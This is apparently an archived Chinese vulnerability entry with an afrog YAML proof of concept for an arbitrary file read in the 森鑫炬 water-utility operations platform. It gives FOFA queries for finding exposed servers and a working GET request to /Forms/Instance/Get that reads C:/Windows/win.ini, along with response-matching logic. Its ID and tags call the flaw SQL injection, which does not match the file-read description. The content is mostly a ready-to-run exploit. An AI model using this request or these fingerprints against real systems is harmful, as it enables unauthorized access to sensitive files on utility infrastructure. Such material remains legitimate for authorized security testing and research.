---
title: 'shuiwu-formsinstanceget-sqli: 森鑫炬水务企业综合运营平台-FormsInstanceGet文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 森鑫炬水务企业综合运营平台
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/shuiwu-formsinstanceget-sqli.yaml
biupoc_url: https://poc.biu.life/ti/XuX6sR-oT30M-GDhLduiJ9ZZfTB-CHbMaYBBZI8jvHuKhe7UVnYbtaydpEe-lfqyT_iGrizhJF0UD5mjlTQjiFVxnrOHrd0sGAJy4fGqSgGLp2JNITYEf8z5g_cWMkB9-sQLvS-hnkjOQlyAz5urG7A9w0Iv8BVsoTU8EP4YcA
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%A3%AE%E9%91%AB%E7%82%AC%E6%B0%B4%E5%8A%A1%E4%BC%81%E4%B8%9A%E7%BB%BC%E5%90%88%E8%BF%90%E8%90%A5%E5%B9%B3%E5%8F%B0/%E6%A3%AE%E9%91%AB%E7%82%AC%E6%B0%B4%E5%8A%A1%E4%BC%81%E4%B8%9A%E7%BB%BC%E5%90%88%E8%BF%90%E8%90%A5%E5%B9%B3%E5%8F%B0%20InstanceGet%20%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96.md
- https://github.com/LJY00008888/-POC
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
- https://ddpoc.com/news.html
---

# shuiwu-formsinstanceget-sqli: 森鑫炬水务企业综合运营平台-FormsInstanceGet文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/XuX6sR-oT30M-GDhLduiJ9ZZfTB-CHbMaYBBZI8jvHuKhe7UVnYbtaydpEe-lfqyT_iGrizhJF0UD5mjlTQjiFVxnrOHrd0sGAJy4fGqSgGLp2JNITYEf8z5g_cWMkB9-sQLvS-hnkjOQlyAz5urG7A9w0Iv8BVsoTU8EP4YcA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：森鑫炬水务企业综合运营平台
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

森鑫炬水务企业综合运营平台 /Forms/Instance/Get 存在任意文件读取漏洞,攻击者可获取系统内部敏感文件内容，造成信息泄露。fofa：title="森鑫炬水务企业综合运营平台 - S8" || (body="Content/easyui.css" && body="重庆森鑫炬科技有限公司")

## PoC

```yaml
id: shuiwu-formsinstanceget-sqli

info:
  name: 森鑫炬水务企业综合运营平台-FormsInstanceGet文件读取漏洞
  author: avic123
  severity: high
  verified: true
  description: |
    森鑫炬水务企业综合运营平台 /Forms/Instance/Get 存在任意文件读取漏洞,攻击者可获取系统内部敏感文件内容，造成信息泄露。
    fofa：title="森鑫炬水务企业综合运营平台 - S8" || (body="Content/easyui.css" && body="重庆森鑫炬科技有限公司")
  reference:
    - https://vip.bdziyi.com/58427/
  tags: shuiwu,sqli
  created: 2025/09/05

rules:
  r0:
    request:
      method: GET
      path: /Forms/Instance/Get?file=C:/Windows/win.ini
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'for 16-bit app support') &&
      response.body.bcontains(b"[extensions]")
expression: r0()
```

独立文件：[`pocs/2025/2025_shuiwu-formsinstanceget-sqli-森鑫炬水务企业综合运营平台-formsinstanceget文件读取漏洞.yaml`](../../pocs/2025/2025_shuiwu-formsinstanceget-sqli-森鑫炬水务企业综合运营平台-formsinstanceget文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/shuiwu-formsinstanceget-sqli.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%A3%AE%E9%91%AB%E7%82%AC%E6%B0%B4%E5%8A%A1%E4%BC%81%E4%B8%9A%E7%BB%BC%E5%90%88%E8%BF%90%E8%90%A5%E5%B9%B3%E5%8F%B0/%E6%A3%AE%E9%91%AB%E7%82%AC%E6%B0%B4%E5%8A%A1%E4%BC%81%E4%B8%9A%E7%BB%BC%E5%90%88%E8%BF%90%E8%90%A5%E5%B9%B3%E5%8F%B0%20InstanceGet%20%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96.md
- https://github.com/LJY00008888/-POC
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
- https://ddpoc.com/news.html
